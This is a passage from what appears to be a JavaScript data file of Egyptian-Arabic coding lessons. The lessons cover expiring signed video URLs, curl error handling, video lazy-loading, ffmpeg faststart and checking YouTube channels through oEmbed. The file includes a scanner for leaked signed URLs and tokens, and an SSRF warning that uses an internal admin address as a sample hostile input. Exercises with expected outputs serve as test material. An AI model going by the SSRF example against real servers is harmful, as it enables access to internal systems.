- [[fs.createReadStream(..., { start, end })]]: [[end]] شامل، وده مطابق لـ HTTP.

الغلطة: [[Content-Length]] لازم [[b - a + 1]] مش [[b - a]]. وتأكد من الوقت قبل [[Range]]. الرابط المنتهي [[403]] للاتنين، مش [[206]].

~~~text الناتج
قبل الانتهاء:
HTTP/1.1 200 OK | Accept-Ranges: bytes
206 2

بعد الانتهاء:
HTTP/1.1 403 Forbidden
403 99
~~~` },
            { lvl: 'تطبيق', t: R`**صلّح:** الأمر ده: [[curl -s -o public/hero.mp4 "$VIDEO_URL"]] اتشغّل بعد ما الرابط انتهى، والصفحة فيها فيديو أسود. اكتشف إيه اللي اتحفظ فعلًا ([[file]] و [[head -c 200]])، واكتب نسخة من الأمر بتفشل بصوت عالي بدل ما تحفظ صفحة خطأ.`, done: R`[[file]] قال XML أو text مش MP4، والنسخة المصلّحة فيها [[-f]] (أو بتفحص [[%{http_code}]]) ورقم خروجها مش صفر لما الرابط منتهي، ومبتسيبش ملف مكانه.`, sol: R`~~~bash الغلط
curl -s -o public/hero.mp4 "$VIDEO_URL"
file public/hero.mp4
head -c 200 public/hero.mp4
~~~
~~~bash dl.sh (الصح)
set -e
VIDEO_URL="$1"
curl -fsS -o public/hero.mp4.tmp "$VIDEO_URL"
mv public/hero.mp4.tmp public/hero.mp4
echo saved
~~~

[[curl -s]] بيخرج بـ [[0]] لأن الطلب نفسه نجح، وبيحفظ أي رد، حتى صفحة الخطأ، باسم [[hero.mp4]]. فالملف موجود والفيديو أسود.

و [[file]] بيقرا أول بايتات، مش الامتداد. و [[head -c 200]] بيوريك نص الخطأ.

**التصليح:**

- [[-f]]: يفشل على [[4xx]]/[[5xx]] ومايحفظش، بكود [[22]].
- [[-S]]: مع [[-s]] يطبع الخطأ بس.
- [[.tmp]] ثم [[mv]]: الملف النهائي بيتغيّر لما التحميل يكمل بس. يعني النسخة السليمة مبتتمسحش لو الرابط وقع.

الغلطة: تكتفي بـ [[-f]] وتحفظ مباشرة. [[-o]] بيفتح الملف قبل ما يخلص، فأي انقطاع في النص بيسيب ملف ناقص.

~~~text الناتج
الغلط:
exit 0  code 403
public/hero.mp4: XML 1.0 document, ASCII text, with no line terminators
<?xml version="1.0"?><Error><Code>AccessDenied</Code><Message>Request has expired</Message></Error>

الصح على رابط منتهي:
curl: (22) The requested URL returned error: 403
exit 22      public/ فاضية

الصح على رابط سليم:
saved
public/hero.mp4: ISO Media, MP4 Base Media v1 [ISO 14496-12:2003]
~~~` },
            { lvl: 'تطبيق', t: R`**قارن وقيس:** على المعمل، احسب البايتات اللي اتحمّلت للفيديو في ٤ ثواني بعرض 591 والفيديو [[display: none]]، وبعدين بعد ما تحط [[src]] بـ [[matchMedia]] بس. استخدم لوج السيرفر أو Network.`, done: R`عندك رقمين: الأول أكبر من صفر (ميجات)، والتاني صفر ومفيش ولا طلب [[.mp4]] في Network.`, sol: R`~~~html قبل
<div class="media"><video src="/hero.mp4" muted autoplay loop playsinline></video></div>
~~~
~~~html بعد
<div class="media"><video id="v" muted autoplay loop playsinline></video></div>
<script>
if (matchMedia("(min-width: 768px)").matches) v.src = "/hero.mp4";
$__lt/script>
~~~

[[display: none]] بيخبّي العنصر من الشاشة، بس **مبيمنعش التحميل**. الـ [[<video src>]] بيتحمّل عادي، فالموبايل بيدفع ميجات لفيديو مش شايفه.

الحل إن الـ [[src]] ميتكتبش أصلًا غير لو الفيديو هيظهر. و [[matchMedia]] نفس شرط الـ CSS، بس في JavaScript. فلازم الرقم يتطابق مع [[767px]].

وخد بالك: بالتغيير ده الفيديو مش هيظهر لو تكبّر النافذة، فزوّد [[addEventListener("change", ...)]] لو الموقع بيتغيّر مقاسه.

الغلطة: تكتب [[preload="none"]] مع [[autoplay]]. autoplay بيكسبه. وتقيس بـ Network من غير Disable cache، فالرقم يبان صفر من الكاش.

عدّاد في السيرفر بيجمع البايتات، بعرض 591 لمدة ٤ ثواني:

~~~text الناتج
display: none        2,655,811 بايت   2 طلب (bytes=0- و bytes=3866624-)
matchMedia + src     0 بايت           0 طلب
~~~` },
            { lvl: 'تحدي', t: R`**دوّر بنفسك:** اعرف من [[man ffmpeg]] أو وثائق ffmpeg يعني إيه [[faststart]]، وبعدين اعمل فيديو بـ [[ffmpeg -f lavfi -i testsrc2=size=1280x720:rate=30 -t 10]] مرة من غير و مرة بـ [[-movflags +faststart]]، وعدّ طلبات [[ERR_ABORTED]] لكل واحد في Playwright.`, done: R`عندك رقمين: من غير faststart فيه طلب لآخر الملف ([[bytes=<رقم كبير>-]]) وإلغاءات أكتر، وبـ faststart الطلب ده اختفى. وكاتب في سطر faststart بيعمل إيه.`, sol: R`~~~bash
ffmpeg -f lavfi -i testsrc2=size=1280x720:rate=30 -t 10 -pix_fmt yuv420p plain.mp4
ffmpeg -i plain.mp4 -c copy -movflags +faststart fast.mp4
~~~
~~~js Playwright
page.on("requestfailed", r => { if (/mp4/.test(r.url())) fails.push(r.failure().errorText); });
await page.goto("http://127.0.0.1:8976/");
await page.waitForTimeout(3000);
console.log(fails.length, fails[0]);
~~~

ملف MP4 فيه **moov atom**: الفهرس، إن كل ثانية فين. و [[ffmpeg]] افتراضيًا بيكتبه في **آخر** الملف، لأنه مبيعرفش الأحجام غير لما يخلص.

فالمتصفح بيبدأ من الأول، ميلاقيش الفهرس، فيقطع الطلب ([[ERR_ABORTED]])، ويطلب آخر الملف. وده طلب زيادة قبل أول frame.

**في سطر:** [[+faststart]] بينقل الـ moov لأول الملف، فالمتصفح يبدأ التشغيل من أول طلب.

و [[-c copy]] مبيعيدش الترميز، فالحجم نفسه. و [[-pix_fmt yuv420p]] عشان يشتغل في كل المتصفحات.

الغلطة: تعتبر [[ERR_ABORTED]] عطل. هنا ده تصرف طبيعي من المتصفح. الدليل على faststart هو طلب [[bytes=<رقم كبير>-]].

~~~text الناتج
                 الحجم      ERR_ABORTED   الطلبات
plain.mp4        3900995    1             bytes=0-  ثم  bytes=3866624-
fast.mp4         3900995    0             bytes=0-
~~~` },
            { lvl: 'تحدي', t: R`**ابني:** [[find-temp-urls.sh]]: بيدوّر في فولدرات الكود على روابط مؤقتة ([[Expires=]] و [[Signature=]] و [[X-Amz-]] و [[token=]]) ويطبع الملف والسطر، ولكل رابط يعمل [[curl -sI --max-time 10]] ويطبع الكود. ويخرج بـ 1 لو لقى أي رابط مؤقت.`, done: R`على مشروع فيه رابط موقّع واحد: بيطبع [[ملف:سطر]] والكود ([[200]] أو [[403]]) ويخرج 1، وعلى مشروع نضيف بيخرج 0 من غير طباعة.`, sol: R`~~~bash find-temp-urls.sh
#!/usr/bin/env bash
# usage: find-temp-urls.sh [folder]
dir=$__{1:-.}
found=0
while IFS= read -r line; do
  file=$__{line%%:*}; rest=$__{line#*:}; num=$__{rest%%:*}; text=$__{rest#*:}
  url=$(printf '%s' "$text" | grep -oE 'https?://[^"'"'"' )>]+' | head -1)
  [ -z "$url" ] && continue
  code=$(curl -sI --max-time 10 -o /dev/null -w '%{http_code}' "$url")
  echo "$file:$num $code"
  found=1
done < <(grep -rnE --exclude-dir=node_modules --exclude-dir=.git --exclude-dir=.next 'Expires=|Signature=|X-Amz-|token=' "$dir")
exit $found
~~~

- [[grep -rnE]]: [[-n]] رقم السطر، فالناتج [[ملف:سطر:نص]].
- [[--exclude-dir]]: عشان متفتحش [[node_modules]].
- [[$__{line%%:*}]] و [[$__{line#*:}]]: يقطعوا السطر عند أول [[:]]. ومش [[cut]] لأن الرابط نفسه فيه [[:]].
- [[< <(...)]]: مش [[| while]]. مع الـ pipe الـ while بتشتغل في subshell، فـ [[found=1]] هتضيع، و exit هيبقى [[0]] دايمًا.
- [[--max-time 10]]: رابط ميّت ميعلقش.
- [[exit $found]]: يقدر CI يوقف.

الغلطة: تدوّر على [[token=]] وتطبع السطر كله في لوج CI. الرابط نفسه سر، فاحذر. وسطر من غير رابط كامل زي [[token=abc]] بيتعدى هنا بـ [[continue]]، بس لسه مشتبه فيه لو عايز تشدّد.

~~~text الناتج
مجلد فيه روابط:
tu/dirty/a.html:1 403
tu/dirty/page.js:1 200
exit 1

مجلد نضيف:
(فاضي)
exit 0
~~~` },
          ],
          ci: [
            { os: [R`ubuntu`, R`macos`, R`windows`], sh: R`bash`, run: R`cat > cdn.js <<'EOF'
const http = require("http");
const body = Buffer.alloc(5000, 7);
http.createServer((q, s) => {
  const exp = Number(new URL(q.url, "http://x").searchParams.get("Expires"));
  if (!exp || Date.now() / 1000 > exp) { s.writeHead(403, { "Content-Type": "application/xml" }); return s.end("<Error>Request has expired</Error>"); }
  const m = /bytes=(\d+)-(\d*)/.exec(q.headers.range || "");
  if (m) { const a = +m[1], b = m[2] ? +m[2] : body.length - 1; s.writeHead(206, { "Content-Type": "video/mp4", "Accept-Ranges": "bytes", "Content-Range": "bytes " + a + "-" + b + "/" + body.length }); return s.end(body.subarray(a, b + 1)); }
  s.writeHead(200, { "Content-Type": "video/mp4", "Accept-Ranges": "bytes", "Content-Length": body.length }); s.end(q.method === "HEAD" ? undefined : body);
}).listen(18950, "127.0.0.1");
EOF
node cdn.js & PID=$!
sleep 1
FUTURE=$(( $(date +%s) + 600 ))
curl -sI "http://127.0.0.1:18950/hero.mp4?Expires=$FUTURE&Signature=x" | head -1
curl -s -r 0-1 -o /dev/null -w "range: %{http_code} %{size_download}\n" "http://127.0.0.1:18950/hero.mp4?Expires=$FUTURE&Signature=x"
curl -sI "http://127.0.0.1:18950/hero.mp4?Expires=1700000000&Signature=x" | head -1
curl -sf -o old.mp4 "http://127.0.0.1:18950/hero.mp4?Expires=1700000000&Signature=x"; echo "curl -f exit=$?"
kill $PID; wait $PID 2>/dev/null; sleep 1`, expect: [R`HTTP/1.1 200 OK`, R`range: 206 2`, R`HTTP/1.1 403 Forbidden`, R`curl -f exit=22`] },
          ],
        },
{
          cmd: "الفيديو ده من القناة دي فعلًا؟",
          title: "تأكد من قناة وعنوان أي فيديو يوتيوب قبل ما تحط لينكه، من غير API key",
          pre: ["web/التعديل وصل؟ curl و grep", { to: "js/fetch و AbortController", why: R`السكربت بيستخدم [[fetch]] و [[res.ok]]` }],
          learn: "تسأل يوتيوب نفسه عن صاحب الفيديو بطلب واحد من غير مفتاح، وتفحص قايمة لينكات كاملة، وتفرّق بين «غلط» و «متأكدتش»، وتقارن باللي مبيتكررش (الـ handle) مش بالاسم المكتوب",
          out: "سكربت بيراجع قايمة فيديوهات: مين صح، ومين من قناة تانية، ومين محدش رد عليه.",
          desc: R`بتجمّع فيديوهات لصفحة مصادر، كلها المفروض من قناة واحدة بتثق فيها. نتيجة البحث كاتبة اسم القناة جنب كل فيديو. حطيت اللينكات، وبعدين اكتشفت إن معظمهم من قنوات تانية: الاسم كان في **العنوان**، مش هو صاحب الفيديو.

نتيجة البحث (أو إجابة الـ AI) **ادّعاء**. يوتيوب نفسه هو اللي يأكده، وعنده باب لكده اسمه **oEmbed**.`,
          example: R`curl -s "https://www.youtube.com/oembed?format=json&url=https://www.youtube.com/watch?v=jNQXAC9IVRw"
node videos.mjs videos.json`,
          lines: [
            R`بيرجّع JSON فيه [[title]] و [[author_name]] و [[author_url]]. والعنوان بين علامتين تنصيص عشان [[&]] و [[?]] ليهم معنى في الـ terminal.`,
            "نفس السؤال لكل لينك في ملف، ومقارنة بالقناة اللي انت متوقعها."
          ],
          try: R`خد آخر ٥ لينكات يوتيوب في أي ملف عندك (README أو ملاحظات)، وحطهم في [[videos.json]] مع القناة اللي **فاكرها**، وشغّل السكربت.`,
          teach: R`## ١. الطلب

oEmbed طريقة متفق عليها بين مواقع كتير: تديها عنوان صفحة، وتديك JSON فيه اللي محتاجه عشان تعرضها. WordPress مثلًا بيستخدمها لما تلزق لينك ويطلع مكانه الفيديو. واحنا هناخد منها حاجتين بس.

~~~bash
curl -s "https://www.youtube.com/oembed?format=json&url=https://www.youtube.com/watch?v=jNQXAC9IVRw"
~~~

~~~json الناتج (أول فيديو اترفع على يوتيوب، ومتقصّر)
{"title":"Me at the zoo","author_name":"jawed","author_url":"https://www.youtube.com/@jawed","type":"video", ...}
~~~

- [[title]]: عنوان الفيديو. أي حد يكتب فيه اللي هو عايزه.
- [[author_name]]: اسم القناة. وده كمان مش فريد: قناتين ممكن يبقى ليهم نفس الاسم.
- [[author_url]]: فيه الـ **handle** ([[@jawed]]). ده الوحيد اللي مبيتكررش، فهو اللي بنقارن بيه.

---

## ٢. لما الرد ميبقاش JSON

اسأل عن رقم مش موجود:

~~~bash
curl -s -w '\n%{http_code} %{content_type}\n' "https://www.youtube.com/oembed?format=json&url=https://www.youtube.com/watch?v=aaaaaaaaaaa"
~~~

~~~text
Bad Request
400 application/json; charset=UTF-8
~~~

بص على السطر التاني: الـ header بيقول [[application/json]] والنص [[Bad Request]] مش JSON. فلو كتبت [[await res.json()]] على طول، السكربت هيقع بـ [[SyntaxError]] من غير ما تعرف ليه. الترتيب الآمن: [[res.ok]]، وبعدين [[JSON.parse]] جوه [[try]].

وممكن تقابل [[403 Forbidden]]: حصل قبل كده في فيديو صاحبه قافل التضمين، وعشان كده السيرفر الوهمي تحت بيقلّدها. المعنى المهم: **دي مش «الفيديو مش موجود»**، ومش «القناة غلط». دي «متأكدتش».

| النتيجة | معناها | تعمل إيه |
|---|---|---|
| [[ok]] | الـ handle هو هو | حط اللينك |
| [[wrong]] | رد سليم، وقناة تانية | شيله |
| [[unknown]] | مفيش إجابة | افتحه بنفسك وبص |

اتنين بس (صح / غلط) هيخلّوك ترمي فيديوهات سليمة، أو الأسوأ: تعدّي اللي محدش رد عليه.

---

## ٣. السكربت

~~~json videos.json
[
  { "url": "https://www.youtube.com/watch?v=potteryAAA01&t=30s", "channel": "@claycorner" },
  { "url": "https://youtu.be/potteryBBB02?si=abc", "channel": "@claycorner" },
  { "url": "https://www.youtube.com/watch?v=potteryCCC03", "channel": "@claycorner" },
  { "url": "https://www.youtube.com/watch?v=potteryDDD04", "channel": "@claycorner" },
  { "url": "https://www.youtube.com/embed/potteryEEE05", "channel": "@claycorner" },
  { "url": "https://www.youtube.com/shorts/potteryZZZ99", "channel": "@claycorner" }
]
~~~

~~~js videos.mjs
// node videos.mjs videos.json     is every video really from the channel we think?
import fs from "node:fs";
const ENDPOINT = process.env.OEMBED ?? "https://www.youtube.com/oembed";

function videoId(address) {
  const u = new URL(address), [first, second] = u.pathname.split("/").filter(Boolean);
  if (u.hostname === "youtu.be") return first;
  return u.searchParams.get("v") ?? (["embed", "shorts", "live"].includes(first) ? second : undefined);
}

async function ask(address) {
  const id = videoId(address);
  if (!id) return { problem: "no video id in this address" };
  const page = "https://www.youtube.com/watch?v=" + id;
  const res = await fetch($__bt$__{ENDPOINT}?format=json&url=$__{encodeURIComponent(page)}$__bt, { signal: AbortSignal.timeout(10_000) });
  const text = await res.text();
  if (!res.ok) return { problem: $__bt$__{res.status} $__{text.slice(0, 40)}$__bt };
  try { return JSON.parse(text); }
  catch { return { problem: $__bt200, but not JSON: $__{text.slice(0, 40)}$__bt }; }
}

const count = { ok: 0, wrong: 0, unknown: 0 };
for (const { url, channel } of JSON.parse(fs.readFileSync(process.argv[2], "utf8"))) {
  const answer = await ask(url).catch((e) => ({ problem: e.message }));
  const handle = answer.author_url?.split("/").pop();
  const state = answer.problem ? "unknown" : handle?.toLowerCase() === channel.toLowerCase() ? "ok" : "wrong";
  count[state]++;
  console.log(state.padEnd(8), url, "\n        ", answer.problem ?? $__bt$__{answer.author_name} ($__{handle}) | $__{answer.title}$__bt);
  await new Promise((r) => setTimeout(r, 200));        // one at a time, and not in a hurry
}
console.log(count);
process.exitCode = count.wrong ? 1 : count.unknown ? 2 : 0;
~~~

- [[videoId]]: نفس الفيديو بيتكتب بـ ٥ أشكال ([[watch?v=]] و [[youtu.be]] و [[shorts]] و [[embed]] و [[live]]). بناخد الرقم ونبني عنوان واحد نضيف، من غير [[&t=30s]] و [[?si=...]].
- [[encodeURIComponent]]: العنوان جوه عنوان. من غيرها أي [[&]] جواه بيقطعه.
- [[ask]] عمرها ما بتقع: كل مشكلة بترجع كـ [[problem]] ومعاها السبب.
- [[setTimeout]] ‏200ms بين كل طلب: سيرفر مش بتاعك، فمتغرقوش.
- الـ exit code: ‏1 لو فيه غلط، و 2 لو فيه حاجة محتاجة عينك.

القايمة دي مخترعة، فجرّبها على سيرفر بيقلّد يوتيوب، وفيه كل الحالات الوحشة:

~~~js fake.mjs
// node fake.mjs     an oEmbed server for the lab: http://127.0.0.1:3441/oembed?url=...
import http from "node:http";
const videos = {
  potteryAAA01: ["Centering clay in 5 minutes", "Clay Corner", "claycorner"],
  potteryBBB02: ["Centering clay | Clay Corner method", "DIY Reuploads", "diyreuploads"],
  potteryCCC03: ["Glazing basics", "Clay Corner", "claycorner-fans"],
};
http.createServer((req, res) => {
  const id = new URL(new URL(req.url, "http://x").searchParams.get("url") ?? "http://x").searchParams.get("v");
  if (id === "potteryDDD04") return res.writeHead(403, { "content-type": "application/json" }).end("Forbidden");
  if (id === "potteryEEE05") return res.writeHead(200, { "content-type": "text/html" }).end("<!doctype html><title>Before you continue</title>");
  if (!videos[id]) return res.writeHead(400, { "content-type": "application/json" }).end("Bad Request");
  const [title, author_name, handle] = videos[id];
  res.writeHead(200, { "content-type": "application/json" });
  res.end(JSON.stringify({ title, author_name, author_url: "https://www.youtube.com/@" + handle, type: "video", version: "1.0" }));
}).listen(3441, "127.0.0.1", () => console.log("fake oEmbed on 3441"));
~~~

~~~bash
node fake.mjs &
OEMBED=http://127.0.0.1:3441/oembed node videos.mjs videos.json
~~~

في PowerShell: افتح terminal تاني لـ [[node fake.mjs]]، وبعدين:

~~~powershell
$env:OEMBED = 'http://127.0.0.1:3441/oembed'
node videos.mjs videos.json
Remove-Item Env:OEMBED
~~~

~~~text
ok       https://www.youtube.com/watch?v=potteryAAA01&t=30s 
         Clay Corner (@claycorner) | Centering clay in 5 minutes
wrong    https://youtu.be/potteryBBB02?si=abc 
         DIY Reuploads (@diyreuploads) | Centering clay | Clay Corner method
wrong    https://www.youtube.com/watch?v=potteryCCC03 
         Clay Corner (@claycorner-fans) | Glazing basics
unknown  https://www.youtube.com/watch?v=potteryDDD04 
         403 Forbidden
unknown  https://www.youtube.com/embed/potteryEEE05 
         200, but not JSON: <!doctype html><title>Before you continu
unknown  https://www.youtube.com/shorts/potteryZZZ99 
         400 Bad Request
{ ok: 1, wrong: 2, unknown: 3 }
~~~

بص على التاني والتالت، دول اللي بيضحكوا على العين:

- **التاني:** [[Clay Corner]] مكتوبة في العنوان، والقناة حد تاني خالص.
- **التالت:** اسم القناة [[Clay Corner]] بالحرف! بس الـ handle [[@claycorner-fans]]. لو كنت بقارن بـ [[author_name]] كان عدّى.

امسح [[OEMBED]] وشغّله على لينكات حقيقية، وهيسأل يوتيوب نفسه.

---

## ٤. اللي الطريقة دي **مش** بتقوله

- إن المحتوى كويس، أو بالمستوى اللي انت عايزه. دي لازم تتفرج.
- إن الفيديو هيفضل موجود. ممكن يتشال بكرة، فشغّل السكربت كل أسبوع من [[schedule]] في GitHub Actions.
- المدة، والتاريخ، وعدد المشاهدات. دول من YouTube Data API، وده محتاج مفتاح.

**بدايل اترفضت:** قراية [[<title>]] من صفحة الفيديو (صفحة كبيرة، وممكن تيجي صفحة موافقة على الـ cookies بدلها، زي الحالة الخامسة)، والـ Data API (مفتاح وحصة يومية عشان سؤال واحد بسيط).

---

## خلاصة

1. اسم في نتيجة بحث = ادّعاء. اسأل المصدر.
2. قارن بالـ handle، مش بالاسم ولا العنوان.
3. تلات نتايج: صح، وغلط، ومتأكدتش.
4. [[content-type]] ممكن يكدب. [[JSON.parse]] جوه [[try]].`,
          deep: {
            why: "لينك غلط في صفحة مصادر بيخلي القارئ يشك في الباقي. والمراجعة بالعين بتفشل بالظبط في الحالات دي، لأن الاسم المتوقع مكتوب قدامك.",
            how: R`كل موقع بيدعم oEmbed ليه عنوان ثابت بيرد على [[?url=]]. القايمة العامة في [[oembed.com/providers.json]]، وفيها أكتر من ٤٠٠ موقع (٤٢٤ يوم ٢٤ ديسمبر ٢٠٢٦).`,
            when: "قايمة مصادر، أو كورس فيه فيديوهات، أو موقع المستخدمين بيلزقوا فيه لينكات، أو أي لينكات جابهالك AI.",
            mistakes: R`تقارن بالعنوان. تحسب أي رد مش 200 «فيديو مش موجود». تنسى علامات التنصيص، فالـ terminal يقطع العنوان عند [[&]]. وتبعت ٥٠٠ طلب مرة واحدة.`
          },
          sol: R`أي [[wrong]] افتحه: يا القناة غيّرت الـ handle، يا كنت فاكر غلط. وأي [[unknown]] بـ [[Invalid URL]]، اللينك نفسه ناقص [[https://]].`,
          ref: [
            { t: "oEmbed specification", url: "https://oembed.com/" },
            { t: "YouTube Help: handles", url: "https://support.google.com/youtube/answer/11585688" },
            { t: "MDN: encodeURIComponent()", url: "https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/encodeURIComponent" }
          ],
          ci: [
            { os: ["ubuntu", "windows", "macos"], sh: "bash", run: R`cat > fake.mjs <<'JS'
// node fake.mjs     an oEmbed server for the lab: http://127.0.0.1:3441/oembed?url=...
import http from "node:http";
const videos = {
  potteryAAA01: ["Centering clay in 5 minutes", "Clay Corner", "claycorner"],
  potteryBBB02: ["Centering clay | Clay Corner method", "DIY Reuploads", "diyreuploads"],
  potteryCCC03: ["Glazing basics", "Clay Corner", "claycorner-fans"],
};
http.createServer((req, res) => {
  const id = new URL(new URL(req.url, "http://x").searchParams.get("url") ?? "http://x").searchParams.get("v");
  if (id === "potteryDDD04") return res.writeHead(403, { "content-type": "application/json" }).end("Forbidden");
  if (id === "potteryEEE05") return res.writeHead(200, { "content-type": "text/html" }).end("<!doctype html><title>Before you continue</title>");
  if (!videos[id]) return res.writeHead(400, { "content-type": "application/json" }).end("Bad Request");
  const [title, author_name, handle] = videos[id];
  res.writeHead(200, { "content-type": "application/json" });
  res.end(JSON.stringify({ title, author_name, author_url: "https://www.youtube.com/@" + handle, type: "video", version: "1.0" }));
}).listen(3441, "127.0.0.1", () => console.log("fake oEmbed on 3441"));
JS
cat > videos.json <<'J'
[
  { "url": "https://www.youtube.com/watch?v=potteryAAA01&t=30s", "channel": "@claycorner" },
  { "url": "https://youtu.be/potteryBBB02?si=abc", "channel": "@claycorner" },
  { "url": "https://www.youtube.com/watch?v=potteryCCC03", "channel": "@claycorner" },
  { "url": "https://www.youtube.com/watch?v=potteryDDD04", "channel": "@claycorner" },
  { "url": "https://www.youtube.com/embed/potteryEEE05", "channel": "@claycorner" },
  { "url": "https://www.youtube.com/shorts/potteryZZZ99", "channel": "@claycorner" }
]
J
cat > videos.mjs <<'JS'
// node videos.mjs videos.json     is every video really from the channel we think?
import fs from "node:fs";
const ENDPOINT = process.env.OEMBED ?? "https://www.youtube.com/oembed";

function videoId(address) {
  const u = new URL(address), [first, second] = u.pathname.split("/").filter(Boolean);
  if (u.hostname === "youtu.be") return first;
  return u.searchParams.get("v") ?? (["embed", "shorts", "live"].includes(first) ? second : undefined);
}

async function ask(address) {
  const id = videoId(address);
  if (!id) return { problem: "no video id in this address" };
  const page = "https://www.youtube.com/watch?v=" + id;
  const res = await fetch($__bt$__{ENDPOINT}?format=json&url=$__{encodeURIComponent(page)}$__bt, { signal: AbortSignal.timeout(10_000) });
  const text = await res.text();
  if (!res.ok) return { problem: $__bt$__{res.status} $__{text.slice(0, 40)}$__bt };
  try { return JSON.parse(text); }
  catch { return { problem: $__bt200, but not JSON: $__{text.slice(0, 40)}$__bt }; }
}

const count = { ok: 0, wrong: 0, unknown: 0 };
for (const { url, channel } of JSON.parse(fs.readFileSync(process.argv[2], "utf8"))) {
  const answer = await ask(url).catch((e) => ({ problem: e.message }));
  const handle = answer.author_url?.split("/").pop();
  const state = answer.problem ? "unknown" : handle?.toLowerCase() === channel.toLowerCase() ? "ok" : "wrong";
  count[state]++;
  console.log(state.padEnd(8), url, "\n        ", answer.problem ?? $__bt$__{answer.author_name} ($__{handle}) | $__{answer.title}$__bt);
  await new Promise((r) => setTimeout(r, 200));        // one at a time, and not in a hurry
}
console.log(count);
process.exitCode = count.wrong ? 1 : count.unknown ? 2 : 0;
JS
node fake.mjs & S=$!
for i in $(seq 1 100); do curl -s -o /dev/null http://127.0.0.1:3441/oembed && break; sleep 0.2; done
OEMBED=http://127.0.0.1:3441/oembed node videos.mjs videos.json || echo "exit $?"
kill $S`, expect: ["Clay Corner (@claycorner-fans)", "403 Forbidden", "{ ok: 1, wrong: 2, unknown: 3 }", "exit 1"] }
          ],
          practice: [
            { lvl: 'سريع', t: R`**احكم:** القناة المطلوبة [[@claycorner]]. قول لكل رد: [[ok]] ولا [[wrong]] ولا [[unknown]]؟

1. [[{"title":"Clay Corner: best of 2025","author_name":"Best Clips","author_url":".../@bestclips"}]]
2. [[{"title":"Untitled","author_name":"Clay  Corner","author_url":".../@ClayCorner"}]]
3. [[Unauthorized]] ومعاها 401
4. صفحة HTML ومعاها 200`, done: "٤ إجابات بسبب لكل واحدة.", sol: R`1. **wrong.** الاسم في العنوان بس.
2. **ok.** العنوان غريب والاسم فيه مسافتين، بس الـ handle هو هو. والحروف الكبيرة مبتفرقش في الـ handle، عشان كده السكربت فيه [[toLowerCase()]].
3. **unknown.** السيرفر رفض يجاوب، ومقالش مين صاحبه.
4. **unknown.** 200 معناها «رديت»، مش «رديت على سؤالك». من غير [[try]] حوالين [[JSON.parse]] السكربت كان هيقع هنا، ومش هيكمّل باقي القايمة.` },
            { lvl: 'تطبيق', t: R`**اختبر الدالة الصغيرة:** انقل [[videoId]] لملف [[id.mjs]] واكتب test فيه ٨ عناوين: watch، وموبايل ومعاه [[list=]] قبل [[v=]]، و youtu.be، و shorts، و embed، و playlist، وصفحة قناة، وموقع **تاني** عنده [[/watch?v=]]. فيه واحد هيقع. صلّحه.`, done: "٧ من ٨ في الأول، و ٨ من ٨ بعد التصليح.", sol: R`~~~js id.test.mjs
import test from "node:test";
import assert from "node:assert/strict";
import { videoId } from "./id.mjs";

for (const [address, id] of [
  ["https://www.youtube.com/watch?v=potteryAAA01", "potteryAAA01"],
  ["https://m.youtube.com/watch?list=PL1&v=potteryAAA01&t=30s", "potteryAAA01"],
  ["https://youtu.be/potteryAAA01?si=x", "potteryAAA01"],
  ["https://www.youtube.com/shorts/potteryAAA01", "potteryAAA01"],
  ["https://www.youtube.com/embed/potteryAAA01?start=5", "potteryAAA01"],
  ["https://www.youtube.com/playlist?list=PL1", undefined],
  ["https://www.youtube.com/@claycorner", undefined],
  ["https://notyoutube.example/watch?v=potteryAAA01", undefined],
]) test(address, () => assert.equal(videoId(address), id));
~~~

~~~text قبل التصليح (node --test --test-reporter=tap id.test.mjs)
not ok 8 - https://notyoutube.example/watch?v=potteryAAA01
# pass 7
# fail 1
~~~

الدالة كانت بتقرا [[v=]] من **أي** موقع. والنتيجة وحشة: السكربت هيسأل يوتيوب عن الرقم، ويقول [[ok]] على لينك رايح لموقع تاني خالص.

~~~js id.mjs
const HOSTS = ["youtube.com", "www.youtube.com", "m.youtube.com", "music.youtube.com"];
export function videoId(address) {
  const u = new URL(address), [first, second] = u.pathname.split("/").filter(Boolean);
  if (u.hostname === "youtu.be") return first;
  if (!HOSTS.includes(u.hostname)) return undefined;
  return u.searchParams.get("v") ?? (["embed", "shorts", "live"].includes(first) ? second : undefined);
}
~~~

~~~text
# pass 8
# fail 0
~~~

[[HOSTS.includes]] مش [[endsWith("youtube.com")]]: التانية كانت هتعدّي [[notyoutube.com]].` },
            { lvl: 'تحدي', t: R`**مش يوتيوب بس:** اكتب [[oembed.mjs]] بياخد أي عنوان، ويدوّر في [[https://oembed.com/providers.json]] على الموقع اللي بيرد عليه، ويسأله. كل موقع عنده [[schemes]] زي [[https://*.youtube.com/watch*]].`, done: "شغال على Vimeo ويوتيوب، وبيقول بوضوح لو مفيش حد بيرد.", sol: R`~~~js oembed.mjs
// node oembed.mjs <address>     find who answers for this address, then ask
const address = process.argv[2];
const providers = await (await fetch("https://oembed.com/providers.json")).json();
const like = (scheme) => new RegExp("^" + scheme.split("*").map((s) => s.replace(/[.+?^$__{}()|[\]\\]/g, "\\$&")).join(".*") + "$");
const found = providers.flatMap((p) => p.endpoints.map((e) => ({ name: p.provider_name, ...e })))
  .find((e) => e.schemes?.some((s) => like(s).test(address)));
if (!found) { console.log("nobody in the list answers for this address"); process.exit(2); }
const endpoint = found.url.replace("{format}", "json");
const res = await fetch($__bt$__{endpoint}?format=json&url=$__{encodeURIComponent(address)}$__bt);
const text = await res.text();
let answer; try { answer = JSON.parse(text); } catch { /* not JSON */ }
console.log(found.name, res.status, answer ? $__bt$__{answer.author_name} | $__{answer.title}$__bt : text.slice(0, 60));
~~~

~~~text
$ node oembed.mjs https://vimeo.com/76979871
Vimeo 200 Vimeo | The New Vimeo Player (You Know, For Videos)
$ node oembed.mjs "https://www.youtube.com/watch?v=jNQXAC9IVRw"
YouTube 200 jawed | Me at the zoo
$ node oembed.mjs https://example.com/x
nobody in the list answers for this address
~~~

- [[like]] بتحوّل [[*]] لـ [[.*]]. وقبلها لازم تعمل escape للنقطة وعلامة الاستفهام، وإلا [[youtube.com]] هتطابق [[youtubeXcom]].
- [[{format}]] موجودة في عنوان بعض المواقع (Vimeo)، فبنبدّلها بـ [[json]].

**لو هتحط ده في موقع:** متطلبش عنوان جابه المستخدم من غير القايمة دي. القايمة هنا حماية كمان، لأن السيرفر مبيطلبش غير مواقع معروفة. من غيرها حد يديك [[http://127.0.0.1/admin]] والسيرفر بتاعك يطلبه (اسمها SSRF).` }
          ]
        },
        {
          cmd: "الرابط بيرجّع 200 والملف مش موجود",
